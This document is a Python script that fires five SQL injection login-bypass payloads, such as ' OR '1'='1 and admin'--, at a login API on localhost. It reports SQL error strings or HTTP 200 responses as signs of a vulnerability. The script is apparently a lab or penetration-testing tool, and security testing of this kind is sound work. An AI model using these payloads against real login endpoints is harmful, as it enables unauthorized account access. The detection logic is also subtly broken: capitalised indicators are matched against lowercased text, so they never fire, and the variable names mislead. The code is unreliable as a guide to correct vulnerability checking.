import requests
import json
import time
from datetime import datetime

def test_sqli():
    url = 'http://127.0.0.1:4000/api/login'
    headers = {'Content-Type': 'application/json'}
    
    # Test payloads for SQL injection
    payloads = [
        {'username': "' OR '1'='1", 'password': 'test'},  # Basic boolean-based
        {'username': "admin'--", 'password': 'test'},  # Comment-based
        {'username': "' OR '1'='1'--", 'password': 'test'},  # Boolean with comment
        {'username': "admin" + chr(39), 'password': 'test'},  # Single quote encoding
        {'username': "1" + chr(39) + "' OR '1'='1", 'password': 'x'},
    ]
    
    print(f"\n[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] SQL Injection Test on Login Endpoint")
    print("=" * 70)
    print(f"Target: {url}")
    print("=" * 70 + "\n")
    
    results = []
    
    for i, payload in enumerate(payloads, 1):
        try:
            start_time = time.time()
            response = requests.post(url, json=payload, headers=headers, timeout=5)
            elapsed = time.time() - start_time
            
            # Check for SQL-specific error indicators
            sql_indicators = [
                'SQL', 'syntax error', 'near', 'SELECT', 'FROM',
                'UNION', 'expected', 'mysql', 'PostgreSQL', 'Oracle'
            ]
            
            has_sqli_indicator = any(indicator in response.text.lower() for indicator in sql_indicators)
            status_differs_200 = response.status_code == 200
            
            print(f"[Test {i}] Payload: username='{payload['username'][:30]}...'")
            print(f"   Status Code: {response.status_code}")
            print(f"   Response Time: {elapsed:.3f}s")
            print(f"   Content-Type: {response.headers.get('Content-Type', 'N/A')}")
            
            # Check response body length and content
            print(f"   Body Length: {len(response.content)} bytes")
            
            if has_sqli_indicator:
                print(f"   ⚠️  SQL ERROR INDICATORS FOUND!")
                results.append({
                    'payload': payload,
                    'status': response.status_code,
                    'sqli_indicator': True,
                    'response': response.text[:500],
                    'elapsed': elapsed
                })
            elif status_differs_200:
                print(f"   ✓ Status code 200 - Possible successful login attempt")
                results.append({
                    'payload': payload,
                    'status': response.status_code,
                    'sqli_indicator': False,
                    'response': response.text[:500],
                    'elapsed': elapsed
                })
            else:
                print(f"   Status: No clear vulnerability indicators")
            
            # Print first 200 chars of body for analysis
            if len(response.content) > 0:
                preview = response.text[:200].encode().decode('unicode_escape', errors='ignore')
                print(f"   Body Preview: {preview}...\n")
                
        except requests.exceptions.RequestException as e:
            print(f"[Test {i}] Request failed: {e}\n")
    
    # Summary
    print("\n" + "=" * 70)
    print("SUMMARY")
    print("=" * 70)
    sqli_founds = [r for r in results if r.get('sqli_indicator')]
    success_logins = [r for r in results if r.get('status') == 200]
    
    print(f"Total Tests: {len(payloads)}")
    print(f"SQL Error Indicators Found: {len(sqli_founds)}")
    print(f"Status Code 200 Responses: {len(success_logins)}")
    
    if sqli_founds:
        print("\n⚠️  POTENTIAL SQL INJECTION VULNERABILITY DETECTED!")
        return True
    elif success_logins:
        print("\n✓ Possible successful authentication via injection")
        return True
    else:
        print("\nNo clear SQL injection indicators found")
        print("Note: Application may use WAF or parameterized queries")
        return False

if __name__ == '__main__':
    test_sqli()
